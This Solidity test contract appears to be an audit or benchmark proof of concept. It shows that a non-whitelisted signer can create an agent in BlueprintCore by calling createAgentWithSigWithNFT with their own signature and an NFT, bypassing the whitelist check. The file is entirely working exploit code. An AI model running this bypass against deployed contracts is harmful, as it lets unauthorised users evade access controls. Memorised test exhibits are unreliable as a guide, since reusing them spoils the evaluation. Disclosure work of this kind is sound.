// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_576_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        uint256 tokenId = 4242;
        nft.mint(signer, tokenId);

        assertFalse(blueprint.isWhitelistUser(signer), "signer unexpectedly whitelisted");

        bytes32 pid = bytes32(uint256(0x576));
        string memory proposal = "base64-proposal";
        string memory serverURL = "app.crestal.network";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        bytes memory data = abi.encodeWithSelector(
            BlueprintCore.createAgentWithSigWithNFT.selector,
            pid,
            proposal,
            address(0),
            serverURL,
            sig,
            tokenId
        );

        bool ok = _bypass("nonWhitelistedCreatesAgentViaSig", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(uint256(blueprint.nftTokenIdMap(tokenId)), uint256(BlueprintCore.Status.Pickup), "NFT not marked used");
        assertTrue(blueprint.getLatestDeploymentRequestID(signer) != bytes32(0), "agent not created");
    }
}
